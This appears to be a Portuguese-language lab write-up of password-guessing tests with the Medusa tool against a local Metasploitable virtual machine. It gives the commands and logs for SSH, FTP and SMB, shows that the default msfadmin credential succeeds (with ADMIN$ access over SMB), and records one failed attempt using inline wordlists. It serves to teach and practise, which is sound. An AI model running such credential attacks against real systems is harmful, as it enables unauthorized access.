Plaintext

2026-12-19 09:41:54 ACCOUNT CHECK: [ssh] Host: 192.168.56.101 (1 of 1, 0 complete) User: msfadmin (1 of 1, 0 complete) Password: S123456n (1 of 1 complete)

- Credencial válida:
   Bash
medusa -h 192.168.56.101 -u msfadmin -p msfadmin -M ssh -t 1
2026-12-19 09:42:33 ACCOUNT CHECK: [ssh] Host: 192.168.56.101 (1 of 1, 0 complete) User: msfadmin (1 of 1, 0 complete) Password: msfadmin (1 of 1 complete)
2026-12-19 09:42:33 ACCOUNT FOUND: [ssh] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS]
    - Evidência: images/ssh-teste.png

- FTP (-M ftp) — Validação positiva:
   Bash:
medusa -h 192.168.56.101 -u msfadmin -p msfadmin -M ftp -t 1

2026-12-19 09:50:51 ACCOUNT CHECK: [ftp] Host: 192.168.56.101 (1 of 1, 0 complete) User: msfadmin (1 of 1, 0 complete) Password: msfadmin (1 of 1 complete)
2026-12-19 09:50:51 ACCOUNT FOUND: [ftp] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS]
    - Evidência: images/ftp-teste.png

- SMB (-M smbnt) — Validação positiva e observação de entrada:
    Bash:
medusa -h 192.168.56.101 -u msfadmin -p msfadmin -M smbnt -t 1

2026-12-19 09:51:49 ACCOUNT CHECK: [smbnt] Host: 192.168.56.101 (1 of 1, 0 complete) User: msfadmin (1 of 1, 0 complete) Password: msfadmin (1 of 1 complete)
2026-12-19 09:51:49 ACCOUNT FOUND: [smbnt] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS (ADMIN$ - Access Allowed)]

  - Tentativa com process substitution (<(...)):
    Bash:
medusa -h 192.168.56.101 -U <(printf "admin\nmsfadmin\n") -P <(printf "123456\nmsfadmin\n") -M smbnt -t 2
FATAL: Failed to create root login thread pool for host: 192.168.56.101
**Nota: O Medusa não aceitou o descritor temporário gerado pelo shell como arquivo de entrada nesse cenário, encerrando com falha de pool de threads.**

    - Evidência: images/smb-teste.png
